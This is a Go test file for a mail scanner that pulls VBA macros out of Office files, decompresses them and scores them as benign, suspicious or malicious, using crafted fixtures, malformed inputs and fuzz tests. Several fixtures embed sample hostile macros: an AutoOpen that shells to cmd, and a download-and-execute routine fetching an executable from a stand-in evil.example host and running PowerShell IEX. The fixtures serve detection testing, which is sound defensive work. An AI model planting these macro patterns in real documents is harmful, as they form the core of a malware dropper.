package scanners

import (
	"bytes"
	"context"
	"encoding/binary"
	"strings"
	"testing"

	"github.com/izm1chael/mailhook/scanners/vba"
)

// ---- crafted MS-OVBA fixtures ----

// vbaTestRecord builds one dir-stream record: id, size, payload.
func vbaTestRecord(id uint16, data []byte) []byte {
	out := make([]byte, 6, 6+len(data))
	binary.LittleEndian.PutUint16(out, id)
	binary.LittleEndian.PutUint32(out[2:], uint32(len(data)))
	return append(out, data...)
}

func vbaTestU16String(s string) []byte {
	var b bytes.Buffer
	for _, r := range s {
		_ = binary.Write(&b, binary.LittleEndian, uint16(r))
	}
	b.Write([]byte{0, 0})
	return b.Bytes()
}

// vbaTestDir builds a dir stream describing one module stream at offset.
func vbaTestDir(streamName string, offset uint32) []byte {
	var d []byte
	// PROJECTSYSKIND: a real dir stream starts with record id 0x0001, i.e.
	// byte 0x01, which must not be mistaken for a compressed container.
	d = append(d, vbaTestRecord(0x0001, []byte{0, 0, 0, 0})...)
	cp := make([]byte, 2)
	binary.LittleEndian.PutUint16(cp, 1252)
	d = append(d, vbaTestRecord(0x0004, cp)...)
	count := make([]byte, 2)
	binary.LittleEndian.PutUint16(count, 1)
	d = append(d, vbaTestRecord(0x000F, count)...)
	d = append(d, vbaTestRecord(0x0019, vbaTestU16String("Module1"))...)
	sn := vbaTestU16String(streamName)
	tail := make([]byte, 6)
	binary.LittleEndian.PutUint16(tail, 0x0032)
	binary.LittleEndian.PutUint32(tail[2:], uint32(len(streamName)))
	sn = append(sn, tail...)
	sn = append(sn, []byte(streamName)...)
	d = append(d, vbaTestRecord(0x001A, sn)...)
	off := make([]byte, 4)
	binary.LittleEndian.PutUint32(off, offset)
	d = append(d, vbaTestRecord(0x0031, off)...)
	d = append(d, vbaTestRecord(0x002B, nil)...)
	return d
}

// vbaTestCompressLiterals wraps src in a valid 0x01 compressed container made
// of literal-only chunks (at most 3000 bytes each so the 12-bit chunk size
// field cannot overflow).
func vbaTestCompressLiterals(src []byte) []byte {
	out := []byte{0x01}
	for len(src) > 0 {
		n := len(src)
		if n > 3000 {
			n = 3000
		}
		chunk := src[:n]
		src = src[n:]
		groups := (n + 7) / 8
		chunkSize := 2 + groups + n
		header := uint16(0x3000) | uint16(chunkSize-3)
		out = append(out, byte(header), byte(header>>8))
		for g := 0; g < groups; g++ {
			out = append(out, 0) // eight literal tokens
			end := (g + 1) * 8
			if end > n {
				end = n
			}
			out = append(out, chunk[g*8:end]...)
		}
	}
	return out
}

func vbaTestProject(t *testing.T, code string) []byte {
	t.Helper()
	preamble := []byte{0xDE, 0xAD, 0xBE, 0xEF}
	module := append(append([]byte{}, preamble...), vbaTestCompressLiterals([]byte(code))...)
	return oleTestCFB(t, []oleTestStream{
		{name: "dir", content: vbaTestDir("Module1", uint32(len(preamble)))},
		{name: "Module1", content: module},
	})
}

// ---- extraction tests ----

func TestExtractVBAModulesCompressed(t *testing.T) {
	code := "Sub AutoOpen()\r\nShell \"cmd /c calc\"\r\nEnd Sub\r\n"
	raw := vbaTestProject(t, code)
	mods := extractVBAModules(raw, false)
	if len(mods) != 1 {
		t.Fatalf("modules = %d, want 1 (%+v)", len(mods), mods)
	}
	if mods[0].Name != "Module1" || !strings.Contains(mods[0].Code, "AutoOpen") || !strings.Contains(mods[0].Code, "cmd /c calc") {
		t.Fatalf("module = %+v", mods[0])
	}
}

func TestExtractVBAModulesRawFallback(t *testing.T) {
	raw := []byte("Sub AutoOpen()\r\nMsgBox \"hi\"\r\nEnd Sub\r\n")
	if mods := extractVBAModules(raw, false); mods != nil {
		t.Fatalf("non-CFB without allowRaw = %+v, want nil", mods)
	}
	mods := extractVBAModules(raw, true)
	if len(mods) != 1 || !strings.Contains(mods[0].Code, "AutoOpen") {
		t.Fatalf("raw fallback = %+v", mods)
	}
}

func TestExtractVBAModulesCodePage(t *testing.T) {
	// Code page 1252: 0x80 is the euro sign.
	if got := decodeVBACodePage([]byte{0x80}, 1252); got != "€" {
		t.Fatalf("cp1252 = %q", got)
	}
	if got := decodeVBACodePage([]byte("héllo"), 65001); got != "héllo" {
		t.Fatalf("utf-8 = %q", got)
	}
	// Unknown code page falls back to 1252 rather than failing.
	if got := decodeVBACodePage([]byte{0x41}, 9999); got != "A" {
		t.Fatalf("fallback = %q", got)
	}
}

func TestParseVBADirMalformed(t *testing.T) {
	cases := [][]byte{
		nil,
		{0x04, 0x00},                         // record id only
		{0x04, 0x00, 0xFF, 0xFF, 0xFF, 0xFF}, // absurd size
		{0x19, 0x00, 0x02, 0x00, 0x00, 0x00, 0x41}, // odd utf16 payload
	}
	for i, dir := range cases {
		cp, mods := parseVBADir(dir)
		if cp == 0 {
			t.Fatalf("case %d: code page 0", i)
		}
		_ = mods
	}
}

// ---- decompression tests ----

func TestVBADecompressLiterals(t *testing.T) {
	src := vbaTestCompressLiterals([]byte("hello world"))
	out, compressed := vbaDecompress(src, 1<<20)
	if !compressed || string(out) != "hello world" {
		t.Fatalf("decompress = %q compressed=%v", out, compressed)
	}
}

func TestVBADecompressCopyToken(t *testing.T) {
	// flag 0x08: three literals then a copy token offset 3 length 3.
	raw := []byte{0x01, 0x05, 0x30, 0x08, 'A', 'B', 'C', 0x00, 0x20}
	out, compressed := vbaDecompress(raw, 100)
	if !compressed || string(out) != "ABCABC" {
		t.Fatalf("decompress = %q compressed=%v, want ABCABC", out, compressed)
	}
}

func TestVBADecompressMalformed(t *testing.T) {
	cases := [][]byte{
		nil,
		{0x01},
		{0x01, 0x00, 0x00},                   // bad chunk signature
		{0x01, 0x03, 0x30, 0x01, 0x00, 0x00}, // copy before any output
		{0x01, 0xFF, 0x3F, 0x01},             // truncated chunk
		{0x01, 0x05, 0x30, 0x01, 0x00},       // token cut in half
		{0x01, 0x05, 0x30, 0x0F, 'A', 'B', 'C', 0xFF, 0xFF}, // offset beyond position
	}
	for i, raw := range cases {
		out, _ := vbaDecompress(raw, 1<<20)
		if len(out) > 1<<20 {
			t.Fatalf("case %d: output %d exceeds cap", i, len(out))
		}
	}
	// The output cap is honoured even for a highly repetitive stream.
	raw := vbaTestCompressLiterals(bytes.Repeat([]byte("A"), 10000))
	out, _ := vbaDecompress(raw, 100)
	if len(out) != 100 {
		t.Fatalf("capped output = %d, want 100", len(out))
	}
}

func TestVBADecompressUncompressedPassthrough(t *testing.T) {
	out, compressed := vbaDecompress([]byte("plain source"), 100)
	if compressed || string(out) != "plain source" {
		t.Fatalf("passthrough = %q compressed=%v", out, compressed)
	}
}

// ---- end-to-end scanner tests ----

func TestOLEInspectCompressedVBAMalicious(t *testing.T) {
	raw := vbaTestProject(t, "Sub AutoOpen()\r\nShell \"cmd /c calc\"\r\nEnd Sub\r\n")
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	for _, token := range []string{vba.TokenAutoExec, vba.TokenCmd} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("missing %s in %+v", token, findings)
		}
	}
	if r.Verdict != "malicious" || r.Score < 90 {
		t.Fatalf("verdict = %q score = %v, want malicious 90", r.Verdict, r.Score)
	}
	for _, f := range findings {
		if f.Token == vba.TokenCmd {
			if f.Module != "Module1" || f.Line == 0 || f.Evidence == "" {
				t.Errorf("finding lacks module/line/evidence: %+v", f)
			}
		}
	}
}

func TestOLEInspectOOXMLCompressedVBA(t *testing.T) {
	project := vbaTestProject(t, "Sub AutoOpen()\r\nx = \"http://evil.example/payload\"\r\nEnd Sub\r\n")
	raw := oleTestZip(t, map[string]string{
		"[Content_Types].xml": `<?xml version="1.0"?><Types/>`,
		"word/vbaProject.bin": string(project),
	})
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.docm", raw)
	if !oleTestHasToken(findings, vba.TokenAutoExec) || !oleTestHasToken(findings, vba.TokenURL) {
		t.Fatalf("missing tokens in %+v", findings)
	}
	if r.Verdict != "suspicious" {
		t.Fatalf("verdict = %q, want suspicious (autoexec + url only)", r.Verdict)
	}
}

func TestOLEInspectBenignMsgBoxMacroSuspicious(t *testing.T) {
	raw := vbaTestProject(t, "Sub AutoOpen()\r\nMsgBox \"hello\"\r\nEnd Sub\r\n")
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	if r.Verdict != "suspicious" || r.Score != 55 {
		t.Fatalf("verdict = %q score = %v, want suspicious 55 (%+v)", r.Verdict, r.Score, findings)
	}
}

func TestOLEInspectDownloadExecuteCritical(t *testing.T) {
	code := "Sub AutoOpen()\r\n" +
		"Set http = CreateObject(\"MSXML2.XMLHTTP\")\r\n" +
		"http.Open \"GET\", \"http://evil.example/x.exe\"\r\n" +
		"http.Send\r\n" +
		"Shell \"powershell -c IEX\"\r\n" +
		"End Sub\r\n"
	raw := vbaTestProject(t, code)
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	if !oleTestHasToken(findings, vba.TokenDownloadExecute) {
		t.Fatalf("missing download_execute in %+v", findings)
	}
	if r.Verdict != "malicious" || r.Score != 95 {
		t.Fatalf("verdict = %q score = %v, want malicious 95", r.Verdict, r.Score)
	}
}

func TestOLEInspectMalformedVBAProject(t *testing.T) {
	// Truncated CFB, garbage dir stream and a zip member full of zeros.
	cases := [][]byte{
		append(append([]byte{}, oleCompoundMagic...), make([]byte, 600)...),
		oleTestCFB(t, []oleTestStream{
			{name: "dir", content: []byte{0xFF, 0xFF, 0xFF, 0xFF, 0x01, 0x02, 0x03}},
		}),
	}
	for i, raw := range cases {
		r, _ := oleTestScan(t, NewOLEInspect(), "bad.doc", raw)
		if r.Scanner != "oleinspect" {
			t.Fatalf("case %d: scanner = %q", i, r.Scanner)
		}
	}
}

func FuzzExtractVBAModules(f *testing.F) {
	f.Add([]byte{})
	f.Add(oleCompoundMagic)
	f.Add([]byte("Sub AutoOpen()\nEnd Sub"))
	f.Add(vbaTestCompressLiterals([]byte("x = Chr(65)")))
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > 1<<20 {
			t.Skip()
		}
		_ = extractVBAModules(data, true)
		_, _ = vbaDecompress(data, 1<<20)
		_, _ = parseVBADir(data)
	})
}

func FuzzAnalyzeVBAProject(f *testing.F) {
	ctx := context.Background()
	f.Add([]byte{})
	f.Add([]byte("Sub AutoOpen()\nShell \"cmd\"\nEnd Sub"))
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > 1<<20 {
			t.Skip()
		}
		_ = vba.Analyze(ctx, []vba.Module{{Name: "fuzz", Code: string(data)}})
	})
}
